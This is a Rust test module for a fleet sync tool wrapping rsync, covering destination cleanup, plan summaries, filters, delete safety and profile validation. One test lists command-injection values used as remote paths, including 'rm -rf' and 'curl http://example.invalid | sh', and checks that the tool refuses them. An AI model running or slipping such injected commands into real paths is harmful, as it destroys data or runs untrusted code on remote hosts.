        let summary = "rsync error: some files/attrs were not transferred (see previous errors) (code 23) at main.c(1338) [generator=3.2.7]\n";
        assert!(only_missing_source_diagnostics(&format!(
            "{missing}{summary}"
        )));
        assert!(only_missing_source_diagnostics(missing));

        // A summary alone names no missing source.
        assert!(!only_missing_source_diagnostics(summary));
        assert!(!only_missing_source_diagnostics(""));
        // An unrelated 23.
        assert!(!only_missing_source_diagnostics(&format!(
            "rsync: [receiver] mkstemp \"/data/.x.abc\" failed: Permission denied (13)\n{summary}"
        )));
        // A missing source beside a permission fault on another file.
        assert!(!only_missing_source_diagnostics(&format!(
            "{missing}rsync: [sender] send_files failed to open \"/srv/out\": Permission denied (13)\n{summary}"
        )));
        // A localized rsync, whose wording this cannot read.
        assert!(!only_missing_source_diagnostics(&format!(
            "rsync: [sender] link_stat \"/srv/logs\" a échoué: Aucun fichier ou dossier de ce nom (2)\n{summary}"
        )));
        // The words without the shape: a missing *destination* directory, and
        // a different exit summary.
        assert!(!only_missing_source_diagnostics(
            "rsync: [Receiver] change_dir#3 \"/data/out\" failed: No such file or directory (2)\n"
        ));
        assert!(!only_missing_source_diagnostics(&format!(
            "{missing}rsync error: error in file IO (code 11) at receiver.c(381) [receiver=3.2.7]\n"
        )));
        assert!(!only_missing_source_diagnostics(&format!(
            "{missing}rsync warning: some files vanished before they could be transferred (code 24)\n"
        )));
    }

    /// A stand-in for `rsync`: `sh -c` with a body that exits with `code` and,
    /// when asked, writes a file into the directory it was pointed at.
    ///
    /// The transfer itself is a process this crate spawns, so the only way to
    /// test what happens around it — the destination it creates, the cleanup
    /// after a failure, the verify hook — is to hand it a different process.
    ///
    /// `sh -c` rather than a script written to disk: a file this process has
    /// just written is briefly `ETXTBSY` for anyone trying to exec it, because
    /// another thread's `fork` between the `open` and the `exec` inherits the
    /// writable descriptor. That is a race in the test, not in the code under
    /// test, and `sh` is never busy.
    #[cfg(feature = "system")]
    fn stub_rsync(code: i32, writes: bool) -> Vec<String> {
        let body = if writes {
            format!("printf 'ok\\n' > \"$1/fetched\"\nexit {code}\n")
        } else {
            format!("exit {code}\n")
        };
        vec![
            "/bin/sh".to_owned(),
            "-c".to_owned(),
            body,
            "stub".to_owned(),
        ]
    }

    #[cfg(feature = "system")]
    fn scratch(name: &str) -> std::path::PathBuf {
        let dir = spacedeck_test_support::scratch_root().join(format!(
            "spacedeck-sync-{}-{}-{name}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map_or(0, |d| d.as_nanos())
        ));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// A pull creates the directory it lands in, and runs the verify hook there.
    ///
    /// rsync creates the last component of a destination but not its parents,
    /// so a pull into `~/fleet/logs/{host}` failed with a bare "No such file or
    /// directory" the first time each host was seen — which is every host, on
    /// the first run.
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_pull_creates_its_destination_and_verifies_what_landed() {
        let dir = scratch("pull");
        let destination = dir.join("logs").join("edge");
        let mut argv = stub_rsync(0, true);
        argv.push(destination.display().to_string());

        let transfer = Transfer {
            host: "edge".to_owned(),
            argv,
            destination: destination.display().to_string(),
            destination_is_remote: false,
            mkpath: false,
            local: None,
        };
        let outcome = execute(&transfer, &stub_rsync(0, false)).await.unwrap();
        assert_eq!(outcome.exit, 0);
        assert_eq!(outcome.verify_exit, Some(0));
        assert!(outcome.ok());
        assert!(destination.join("fetched").exists(), "the transfer ran");
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A host that never answered must not leave an empty directory behind: an
    /// empty `~/screencap/nova/` reads as "this machine has no recordings"
    /// rather than "this machine was not reachable".
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_failed_pull_takes_back_the_directory_it_created() {
        let dir = scratch("failed");
        let destination = dir.join("logs").join("nova");
        let mut argv = stub_rsync(30, false);
        argv.push(destination.display().to_string());

        let transfer = Transfer {
            host: "nova".to_owned(),
            argv,
            destination: destination.display().to_string(),
            destination_is_remote: false,
            mkpath: false,
            local: None,
        };
        let outcome = execute(&transfer, &[]).await.unwrap();
        assert_eq!(outcome.exit, 30);
        assert!(!outcome.ok());
        assert!(
            !destination.exists(),
            "an empty directory left behind reads as an empty result"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// Only a directory this transfer created is a directory it may take away
    /// again: an operator's own folder survives a failed pull, whatever is in
    /// it.
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_destination_that_was_already_there_is_not_ours_to_remove() {
        let dir = scratch("existing");
        let destination = dir.join("mine");
        std::fs::create_dir_all(&destination).unwrap();
        let mut argv = stub_rsync(23, false);
        argv.push(destination.display().to_string());

        let transfer = Transfer {
            host: "nova".to_owned(),
            argv,
            destination: destination.display().to_string(),
            destination_is_remote: false,
            mkpath: false,
            local: None,
        };
        let outcome = execute(&transfer, &[]).await.unwrap();
        assert!(!outcome.ok());
        assert!(
            destination.exists(),
            "the operator's own directory survives"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A verify hook on a failed transfer would check a knowingly incomplete
    /// tree and report a second failure for the same cause.
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_failed_transfer_is_not_verified() {
        let dir = scratch("noverify");
        let destination = dir.join("out");
        let mut argv = stub_rsync(23, false);
        argv.push(destination.display().to_string());
        // A verify hook that would show up in the outcome if it ran at all.
        let verify = stub_rsync(7, false);

        let transfer = Transfer {
            host: "nova".to_owned(),
            argv,
            destination: destination.display().to_string(),
            destination_is_remote: false,
            mkpath: false,
            local: None,
        };
        let outcome = execute(&transfer, &verify).await.unwrap();
        assert_eq!(outcome.verify_exit, None);
        std::fs::remove_dir_all(&dir).ok();
    }

    /// `rsync` missing is named as such: the alternative is a fleet-wide sync
    /// that reports every host as failed for a reason on this machine.
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_missing_rsync_is_not_a_fleet_of_failures() {
        let dir = scratch("missing");
        let transfer = Transfer {
            host: "edge".to_owned(),
            argv: vec![dir.join("no-such-rsync").display().to_string()],
            destination: String::new(),
            destination_is_remote: true,
            mkpath: false,
            local: None,
        };
        let error = execute(&transfer, &[]).await.unwrap_err();
        assert!(matches!(error, SyncError::NotRunnable { .. }), "{error}");
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A local destination setup failure is returned before the mocked rsync
    /// process starts, with enough guidance to fix the parent rather than a
    /// generic transfer failure.
    #[cfg(feature = "system")]
    #[tokio::test]
    async fn a_pull_reports_local_destination_creation_failure_truthfully() {
        let dir = scratch("destination-error");
        let blocker = dir.join("parent-file");
        std::fs::write(&blocker, "not a directory").unwrap();
        let destination = blocker.join("logs").join("edge");
        let marker = dir.join("rsync-started");
        let transfer = Transfer {
            host: "edge".to_owned(),
            argv: vec![
                "/bin/sh".to_owned(),
                "-c".to_owned(),
                "touch \"$1\"".to_owned(),
                "stub-rsync".to_owned(),
                marker.display().to_string(),
            ],
            destination: destination.display().to_string(),
            destination_is_remote: false,
            mkpath: false,
            local: None,
        };

        let error = execute(&transfer, &[]).await.unwrap_err();
        assert!(
            matches!(
                &error,
                SyncError::DestinationCreate { path, .. }
                    if path == &destination.display().to_string()
            ),
            "{error}"
        );
        assert!(
            error
                .to_string()
                .contains("create the parent directory first"),
            "{error}"
        );
        assert!(!marker.exists(), "rsync must not start after setup fails");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(feature = "system")]
    #[test]
    fn an_unreachable_host_is_not_reported_as_an_absent_source() {
        let down = outcome(
            255,
            "ssh: connect to host nova port 22: Connection timed out\n",
        );
        assert!(!down.source_absent());
    }

    fn push() -> SyncProfile {
        toml::from_str(
            r#"
direction = "push"
sources = ["~/ws/code/my_project"]
to = "@queues:~/ws"
exclude = ["__pycache__/", ".git/"]
"#,
        )
        .unwrap()
    }

    #[test]
    fn compression_defaults_follow_inventory_tags_and_explicit_profiles_win() {
        let mut host = Host {
            name: "fixture".to_owned(),
            addr: "fixture.invalid".to_owned(),
            local: false,
            peer_addr: None,
            tags: Vec::new(),
            gpus: 0,
            slots: 1,
            slots_explicit: false,
            strict_gpu: false,
            path: None,
            state_root: None,
            mac: None,
            reserve: None,
            identity: None,
        };
        for local in [false, true] {
            host.local = local;
            for lan in [false, true] {
                host.tags = if lan {
                    vec!["lan".to_owned()]
                } else {
                    Vec::new()
                };
                for explicit in [None, Some(false), Some(true)] {
                    for mut profile in [
                        SyncProfile::copy(
                            "fixture",
                            vec!["/tmp/source".to_owned()],
                            "/tmp/destination",
                        ),
                        SyncProfile::fetch("fixture", "/tmp/source", "/tmp/destination"),
                    ] {
                        profile.compress = explicit;
                        let transfer = profile.transfer_for_host("fixture", &host, false).unwrap();
                        assert_eq!(
                            transfer.argv.iter().any(|arg| arg == "--compress"),
                            explicit.unwrap_or(!lan),
                            "local={local}, lan={lan}, explicit={explicit:?}"
                        );
                    }
                }
            }
        }
        let mut profile = push();
        for explicit in [None, Some(false), Some(true)] {
            profile.compress = explicit;
            let transfer = profile
                .transfer("fixture", "fixture", "fixture.invalid", false)
                .unwrap();
            assert_eq!(
                transfer.argv.iter().any(|arg| arg == "--compress"),
                explicit.unwrap_or(true)
            );
        }
        let profile: SyncProfile = toml::from_str("direction='push'\nsources=['/tmp/source']\nto='fixture:/tmp/destination'\ncompress=false").unwrap();
        assert_eq!(profile.compress, Some(false));
    }

    /// A pull whose `into` has no `{host}`, so every machine lands in one place.
    ///
    /// Nothing forbids writing this, which is why the concurrency decision has
    /// to be made from the transfers rather than from the direction.
    #[cfg(feature = "system")]
    fn collapsing_pull() -> SyncProfile {
        toml::from_str(
            r#"
direction = "pull"
from = "@work:~/ws/my_project/logs"
into = "~/fleet/logs"
"#,
        )
        .unwrap()
    }

    fn pull() -> SyncProfile {
        toml::from_str(
            r#"
direction = "pull"
from = "@work:~/ws/my_project/logs"
into = "~/fleet/logs/{host}"
include = ["*.mp4", "*.json"]
prune_empty_dirs = true
"#,
        )
        .unwrap()
    }

    #[test]
    fn a_push_plan_summary_uses_transfer_order_and_hides_rsync_options() {
        let mut profile = push();
        profile.sources = vec!["/source one".to_owned(), "/source-two".to_owned()];
        profile.to = Some("@work:/remote path".to_owned());
        profile.delete = true;
        profile.rsync_args = vec!["--private-sentinel".to_owned()];
        let transfers = [
            profile
                .transfer("push", "h2", "2001:db8::2", false)
                .unwrap(),
            profile
                .transfer("push", "h1", "2001:db8::1", false)
                .unwrap(),
        ];

        let summary = profile.plan_summary("push", &transfers);
        assert!(
            summary
                .contains("(push) across 2 host(s); configured delete=on, configured verify=off")
        );
        let h2 = summary.find("  h2: push").unwrap();
        let h1 = summary.find("  h1: push").unwrap();
        assert!(
            h2 < h1,
            "the selected host order must be preserved: {summary}"
        );
        assert!(summary.contains("\"/source one\", \"/source-two\""));
        assert!(summary.contains("\"[2001:db8::2]:/remote path\""));
        assert!(!summary.contains("--private-sentinel"), "{summary}");
    }

    #[test]
    fn a_pull_plan_summary_shows_concrete_paths_and_modes_without_hook_argv() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:/remote path"
into = "/tmp/fleet/{host}"
delete = true
verify = ["sha256sum", "-c", "private-manifest"]
rsync_args = ["--private-sentinel"]
"#,
        )
        .unwrap();
        let transfers = [
            profile
                .transfer("pull", "h2", "[2001:db8::2]", false)
                .unwrap(),
            profile
                .transfer("pull", "h1", "2001:db8::1", false)
                .unwrap(),
        ];

        let summary = profile.plan_summary("pull", &transfers);
        assert!(
            summary.contains("(pull) across 2 host(s); configured delete=on, configured verify=on")
        );
        assert!(summary.contains("\"[2001:db8::2]:/remote path\" -> \"/tmp/fleet/h2\""));
        assert!(summary.contains("\"[2001:db8::1]:/remote path\" -> \"/tmp/fleet/h1\""));
        assert!(!summary.contains("sha256sum"), "{summary}");
        assert!(!summary.contains("private-manifest"), "{summary}");
        assert!(!summary.contains("--private-sentinel"), "{summary}");
    }

    #[test]
    fn a_delete_option_in_hidden_rsync_args_does_not_look_like_delete_is_off() {
        let mut profile = push();
        profile.rsync_args = vec!["--delete".to_owned(), "--private-sentinel".to_owned()];
        let transfer = profile.transfer("push", "h1", "h1.example", false).unwrap();

        let summary = profile.plan_summary("push", &[transfer]);
        assert!(summary.contains("configured delete=off"), "{summary}");
        assert!(
            summary.contains(
                "Additional rsync options configured: 2 (not shown; may alter transfer behavior)."
            ),
            "{summary}"
        );
        assert!(!summary.contains("--delete"), "{summary}");
        assert!(!summary.contains("--private-sentinel"), "{summary}");
    }

    #[test]
    fn a_push_sends_local_sources_to_the_remote_root() {
        let transfer = push()
            .transfer("push-code", "queue1", "queue1.ts.net", false)
            .unwrap();
        assert_eq!(transfer.argv[0], "rsync");
        // The remote root keeps its tilde: the shell rsync starts on the target
        // expands that one.
        assert_eq!(transfer.argv.last().unwrap(), "queue1.ts.net:~/ws");
        // The local source must not. rsync is spawned without a shell, so a
        // tilde left in place is resolved against rsync's working directory and
        // the push dies with `change_dir "<cwd>/~/ws/code" failed`.
        let home = std::env::var("HOME").unwrap();
        assert!(
            transfer
                .argv
                .contains(&format!("{home}/ws/code/my_project")),
            "{:?}",
            transfer.argv
        );
        assert!(transfer.destination_is_remote);
    }

    #[test]
    fn an_ipv6_address_is_bracketed_in_the_rsync_remote_spec() {
        // The inventory accepts a bare `2001:db8::1`, and rsync splits
        // `2001:db8::1:/path` at the first colon. A literal is bracketed once,
        // zone included, because rsync strips its own brackets before the
        // spelling reaches ssh.
        let last = |addr: &str| {
            push()
                .transfer("push-code", "h", addr, false)
                .unwrap()
                .argv
                .last()
                .unwrap()
                .clone()
        };
        assert_eq!(last("2001:db8::1"), "[2001:db8::1]:~/ws");
        assert_eq!(last("fe80::1%eth0"), "[fe80::1%eth0]:~/ws");
        assert_eq!(last("[2001:db8::1]"), "[2001:db8::1]:~/ws");
        assert_eq!(last("10.254.0.2"), "10.254.0.2:~/ws");
        assert_eq!(last("queue1.ts.net"), "queue1.ts.net:~/ws");

        // The pull side is the same spelling, at the source position.
        let transfer = pull().transfer("pull-logs", "h", "::1", false).unwrap();
        let source = transfer.argv.iter().find(|a| a.ends_with("/logs")).unwrap();
        assert_eq!(source, "[::1]:~/ws/my_project/logs");
    }

    #[cfg(feature = "system")]
    #[test]
    fn a_pull_without_host_in_its_destination_is_not_run_concurrently() {
        // Two hosts pulling into one directory. Serially this is "the last one
        // home wins", which is wrong but coherent; concurrently it is two
        // rsyncs interleaving into the same tree.
        let profile = collapsing_pull();
        let one = profile
            .transfer("pull-logs", "edge", "edge", false)
            .unwrap();
        let two = profile
            .transfer("pull-logs", "queue1", "queue1", false)
            .unwrap();
        assert_eq!(one.destination, two.destination);
        assert!(!super::can_run_concurrently(&[one, two]));
    }

    #[cfg(feature = "system")]
    #[test]
    fn distinct_destinations_may_overlap() {
        let separate = pull();
        let one = separate
            .transfer("pull-logs", "edge", "edge", false)
            .unwrap();
        let two = separate
            .transfer("pull-logs", "queue1", "queue1", false)
            .unwrap();
        assert!(super::can_run_concurrently(&[one, two]));

        // A push is distinct by construction: the destination names the host.
        let pushed = push();
        let a = pushed.transfer("push-code", "edge", "edge", false).unwrap();
        let b = pushed
            .transfer("push-code", "queue1", "queue1", false)
            .unwrap();
        assert!(super::can_run_concurrently(&[a, b]));
    }

    #[test]
    fn a_pull_keeps_hosts_in_separate_directories() {
        // Without `{host}` a fleet-wide pull has ten machines overwrite each
        // other in one directory, and the last one home wins.
        let one = pull().transfer("pull-logs", "edge", "edge", false).unwrap();
        let two = pull()
            .transfer("pull-logs", "queue1", "queue1", false)
            .unwrap();
        let home = std::env::var("HOME").unwrap();
        // Expanded, because this destination is created on this machine: an
        // unexpanded one made a directory literally named `~` under whatever
        // the working directory happened to be.
        assert_eq!(one.destination, format!("{home}/fleet/logs/edge"));
        assert_eq!(two.destination, format!("{home}/fleet/logs/queue1"));
        assert!(!one.destination_is_remote);
    }

    #[test]
    fn an_include_list_gets_the_idiom_that_actually_works() {
        // A bare `--include=*.mp4` transfers nothing: the directories holding
        // the files are excluded before rsync descends into them.
        let transfer = pull().transfer("pull-logs", "edge", "edge", false).unwrap();
        let filters: Vec<&String> = transfer
            .argv
            .iter()
            .filter(|a| a.starts_with("--include") || a.starts_with("--exclude"))
            .collect();
        assert_eq!(
            filters,
            vec![
                "--include=*/",
                "--include=*.mp4",
                "--include=*.json",
                "--exclude=*"
            ]
        );
        assert!(transfer.argv.contains(&"--prune-empty-dirs".to_owned()));
    }

    /// `delete = true` reaches rsync, and says what it is about to remove.
    ///
    /// Without the key, deletion never reaches a target at all: a file removed
    /// from a pushed source stays on every host, and a renamed provisioning
    /// wrapper lingers there hashed and re-runnable. `--delete-after` rather
    /// than the default `--delete-during`, so a transfer that dies partway has
    /// already sent everything before it removes anything.
    #[test]
    fn a_delete_profile_removes_after_sending_and_itemises_what_goes() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["~/.local/share/chezmoi/"]
to = "@dotfile-hosts:~/.local/share/chezmoi/"
exclude = [".git/"]
delete = true
"#,
        )
        .unwrap();
        let transfer = profile
            .transfer("push-dotfiles", "fieldnode", "fieldnode", true)
            .unwrap();
        assert!(transfer.argv.contains(&"--delete-after".to_owned()));
        assert!(transfer.argv.contains(&"--itemize-changes".to_owned()));
        assert!(transfer.argv.contains(&"--dry-run".to_owned()));

        // Off unless asked for: this is the one flag here that destroys data on
        // the far side.
        let plain: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["~/code/"]
to = "@work:~/code/"
"#,
        )
        .unwrap();
        let transfer = plain.transfer("push-code", "edge", "edge", false).unwrap();
        assert!(!transfer.argv.iter().any(|a| a.starts_with("--delete")));
    }

    /// A fleet-wide pull that deletes into one shared directory is refused.
    ///
    /// Each host in turn would remove everything the previous ones fetched, so
    /// the profile ends having collected one host's files and destroyed the
    /// rest. There is no reading of that configuration under which it is what
    /// someone meant.
    #[test]
    fn deleting_into_a_path_every_host_shares_is_refused_rather_than_run() {
        let shared: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/logs"
delete = true
"#,
        )
        .unwrap();
        assert!(matches!(
            shared.validate("pull-logs"),
            Err(SyncError::DeleteIntoSharedPath { .. })
        ));

        let scoped: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/logs/{host}"
delete = true
"#,
        )
        .unwrap();
        assert!(scoped.validate("pull-logs").is_ok());
    }

    #[test]
    fn user_excludes_come_before_includes_so_they_win() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:~/logs"
into = "~/l/{host}"
include = ["*.json"]
exclude = ["secret/"]
"#,
        )
        .unwrap();
        let transfer = profile.transfer("p", "edge", "edge", false).unwrap();
        let exclude = transfer
            .argv
            .iter()
            .position(|a| a == "--exclude=secret/")
            .unwrap();
        let include = transfer
            .argv
            .iter()
            .position(|a| a == "--include=*.json")
            .unwrap();
        assert!(exclude < include, "rsync takes the first matching rule");
    }

    #[test]
    fn a_dry_run_says_so_to_rsync_as_well() {
        let transfer = push().transfer("push-code", "s1", "s1", true).unwrap();
        assert!(transfer.argv.contains(&"--dry-run".to_owned()));
    }

    #[test]
    fn the_host_set_comes_from_the_remote_endpoint() {
        assert_eq!(push().host_set("p").unwrap(), "@queues");
        assert_eq!(pull().host_set("p").unwrap(), "@work");
    }

    #[test]
    fn a_path_containing_a_colon_still_parses() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["a"]
to = "edge:~/runs/2026-01-01T00:00:00"
"#,
        )
        .unwrap();
        // Split on the first colon: a host-set expression has none, a path may
        // have several, and a timestamped run directory always does.
        assert_eq!(profile.host_set("p").unwrap(), "edge");
        let transfer = profile.transfer("p", "edge", "edge", false).unwrap();
        assert_eq!(
            transfer.argv.last().unwrap(),
            "edge:~/runs/2026-01-01T00:00:00"
        );
    }

    #[test]
    fn a_push_without_sources_is_refused() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
to = "@queues:~/ws"
"#,
        )
        .unwrap();
        assert!(matches!(
            profile.validate("p"),
            Err(SyncError::Incomplete {
                missing: "sources",
                ..
            })
        ));
    }

    #[test]
    fn a_verify_hook_on_a_push_is_refused_rather_than_quietly_skipped() {
        // The hook runs as a local process in the destination directory, and a
        // push's destination is on another machine — so `execute` skipped it,
        // and `ok()` treats a skipped verification as a passed one. The profile
        // reported every transfer verified while verifying nothing, which is
        // the shape of failure this whole layer exists to avoid.
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["~/ws/"]
to = "@queues:~/ws"
verify = ["sha256sum", "-c", "manifest.txt"]
"#,
        )
        .unwrap();
        assert!(matches!(
            profile.validate("p"),
            Err(SyncError::VerifyOnPush { .. })
        ));

        // The same hook on a pull is exactly what the key is for.
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@queues:~/runs"
into = "~/fleet/{host}"
verify = ["sha256sum", "-c", "manifest.txt"]
"#,
        )
        .unwrap();
        assert!(profile.validate("p").is_ok());
    }

    #[test]
    fn a_pull_without_into_is_refused() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:~/logs"
"#,
        )
        .unwrap();
        assert!(matches!(
            profile.validate("p"),
            Err(SyncError::Incomplete {
                missing: "into",
                ..
            })
        ));
    }

    #[test]
    fn a_mistyped_variable_in_into_is_named_rather_than_left_literal() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "pull"
from = "@work:~/logs"
into = "~/fleet/{hostname}"
"#,
        )
        .unwrap();
        let error = profile.validate("p").unwrap_err();
        assert!(error.to_string().contains("hostname"), "{error}");
    }

    #[test]
    fn an_endpoint_without_a_colon_is_refused() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["a"]
to = "@queues"
"#,
        )
        .unwrap();
        assert!(matches!(
            profile.validate("p"),
            Err(SyncError::MalformedEndpoint { .. })
        ));
    }

    #[test]
    fn an_unknown_profile_name_lists_the_ones_that_exist() {
        let mut profiles = BTreeMap::new();
        profiles.insert("push-code".to_owned(), push());
        profiles.insert("pull-logs".to_owned(), pull());
        let error = lookup(&profiles, "pull-log").unwrap_err();
        // Sorted, not insertion-ordered: a `BTreeMap` holds the profiles, and
        // an alphabetical list is what a human scans for their typo anyway.
        assert!(
            error.to_string().contains("pull-logs, push-code"),
            "{error}"
        );
    }

    #[test]
    fn a_misspelled_profile_key_is_refused_rather_than_ignored() {
        let result: Result<SyncProfile, _> = toml::from_str(
            r#"
direction = "push"
sources = ["a"]
to = "edge:~/ws"
excludes = ["x"]
"#,
        );
        assert!(result.is_err(), "a silently ignored exclude ships secrets");
    }
    #[test]
    fn a_one_off_copy_builds_the_argv_the_written_profile_would_have() {
        // The claim the design makes is that `copy` is the same transfer as a profile
        // and not a second implementation of one. The way to check that is to
        // write the profile and compare argv.
        let written: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["~/models/policy.safetensors"]
to = "@queues:~/models"
"#,
        )
        .unwrap();
        let one_off = SyncProfile::copy(
            "@queues",
            vec!["~/models/policy.safetensors".to_owned()],
            "~/models",
        );
        assert_eq!(one_off, written);
        assert_eq!(
            one_off.transfer("copy", "queue1", "queue1", false).unwrap(),
            written
                .transfer("push-model", "queue1", "queue1", false)
                .unwrap()
        );
    }

    #[test]
    fn a_fetch_with_host_in_the_destination_lands_each_host_somewhere_of_its_own() {
        let one_off = SyncProfile::fetch("@work", "~/runs", "~/fleet/runs/{host}");
        one_off.check_one_destination_per_host(3).unwrap();
        let first = one_off.transfer("fetch", "edge", "edge", false).unwrap();
        let second = one_off
            .transfer("fetch", "ghost1", "ghost1", false)
            .unwrap();
        assert!(first.destination.ends_with("/fleet/runs/edge"));
        assert!(second.destination.ends_with("/fleet/runs/ghost1"));
        assert_ne!(first.destination, second.destination);
        assert!(!first.destination_is_remote);
    }

    #[test]
    fn a_fetch_from_several_hosts_into_one_directory_is_refused_by_name() {
        let one_off = SyncProfile::fetch("@work", "~/runs", "~/fleet/runs");
        // One host is not a collision, so it is allowed: `fetch edge ~/runs
        // ~/here` is the ordinary use.
        one_off.check_one_destination_per_host(1).unwrap();
        let error = one_off.check_one_destination_per_host(4).unwrap_err();
        assert!(
            matches!(error, SyncError::FetchIntoSharedPath { hosts: 4, .. }),
            "{error}"
        );
        // Named, so the reader knows which flag to reach for.
        assert!(error.to_string().contains("{host}"), "{error}");
    }

    #[test]
    fn a_remote_path_that_would_run_a_command_is_refused() {
        // rsync hands a remote path to a shell on the far side — that is how
        // `~` expands — so a path is a command unless something says otherwise.
        for path in [
            "~/ws; rm -rf ~/data",
            "~/ws/$(id)",
            "~/ws/`id`",
            "~/ws && curl http://example.invalid | sh",
            "~/ws\nrm -rf /",
        ] {
            let profile: SyncProfile = toml::from_str(&format!(
                "direction = \"push\"\nsources = [\"~/code\"]\nto = \"@work:{}\"\n",
                path.replace('\n', "\\n")
            ))
            .unwrap();
            assert!(
                matches!(
                    profile.transfer("p", "nova", "nova.example", true),
                    Err(SyncError::UnsafeRemotePath { .. })
                ),
                "{path} was accepted"
            );
        }
    }

    #[test]
    fn inventory_free_validation_is_structural_but_remote_transfer_stays_restricted() {
        let profile: SyncProfile = toml::from_str(
            r#"
direction = "push"
sources = ["/tmp/source"]
to = "@all:/tmp/a$b"
"#,
        )
        .unwrap();

        // Backend selection has not happened yet, so validation must not apply
        // an SSH shell rule to a path that may be a literal local argv value.
        profile.validate("mixed").unwrap();
        assert!(matches!(
            profile.transfer("mixed", "remote", "remote.example", true),
            Err(SyncError::UnsafeRemotePath { character: '$', .. })
        ));
    }

    #[test]
    fn a_remote_path_rsync_would_send_to_a_daemon_is_refused() {
        // `@h::module` splits into the host set `@h` and the path `:module`,
        // and `addr` + `:` + `:module` is rsync's daemon syntax: a TCP
        // connection to port 873, not a path over SSH.
        for profile in [
            "direction = \"push\"\nsources = [\"~/code\"]\nto = \"@h::module\"\n",
            "direction = \"pull\"\nfrom = \"@h::module/logs\"\ninto = \"~/fleet/{host}\"\n",
        ] {
            let profile: SyncProfile = toml::from_str(profile).unwrap();
            for addr in ["nova.example", "fe80::1"] {
                let refused = profile.transfer("daemon", "nova", addr, true);
                assert!(
                    matches!(
                        refused,
                        Err(SyncError::UnsafeRemotePath { character: ':', ref path, .. })
                            if path.starts_with(':')
                    ),
                    "{refused:?}"
                );
            }
        }

        // A colon after the first character stays a path: timestamped run
        // directories are the reason the endpoint splits on the first colon.
        let timestamped: SyncProfile = toml::from_str(
            "direction = \"pull\"\nfrom = \"@h:~/runs/2026-01-01T00:00:00\"\ninto = \"~/fleet/{host}\"\n",
        )
        .unwrap();
        assert!(
            timestamped
                .transfer("ts", "nova", "nova.example", true)
                .is_ok()
        );
    }

    #[test]
    fn rsync_args_cannot_supply_an_option_terminator_but_keep_other_tokens() {
        let mut profile = push();
        profile.rsync_args = vec!["--rsh".to_owned(), "ssh -o BatchMode=yes".to_owned()];
        let transfer = profile.transfer("push", "h1", "h1.example", false).unwrap();
        let separator = transfer
            .argv
            .iter()
            .rposition(|argument| argument == "--")
            .unwrap();
        assert_eq!(
            &transfer.argv[separator - 2..separator],
            ["--rsh", "ssh -o BatchMode=yes"]
        );

        profile.rsync_args.push("--".to_owned());
        let error = profile.validate("push").unwrap_err();
        assert!(matches!(
            error,
            SyncError::RsyncArgsOptionTerminator { ref name } if name == "push"
        ));
        assert_eq!(
            error.to_string(),
            "sync profile \"push\": rsync_args cannot contain the standalone option terminator --"
        );
    }

    #[test]
    fn a_remote_path_keeps_the_expansions_profiles_actually_use() {
        // `~` and globs stay: every documented profile uses the first, and
        // refusing the second would be a behaviour change with no defence
        // behind it. `-s`/`--protect-args` would have taken both away.
        for path in ["~/ws", "~/ws/logs/*.json", "/scratch/data", "~/ws/run[1-5]"] {
            let profile: SyncProfile = toml::from_str(&format!(
                "direction = \"pull\"\nfrom = \"@work:{path}\"\ninto = \"~/fleet/{{host}}\"\n"
            ))
            .unwrap();
            assert!(
                profile.transfer("p", "nova", "nova.example", true).is_ok(),
                "{path} was refused"
            );
        }
    }
}
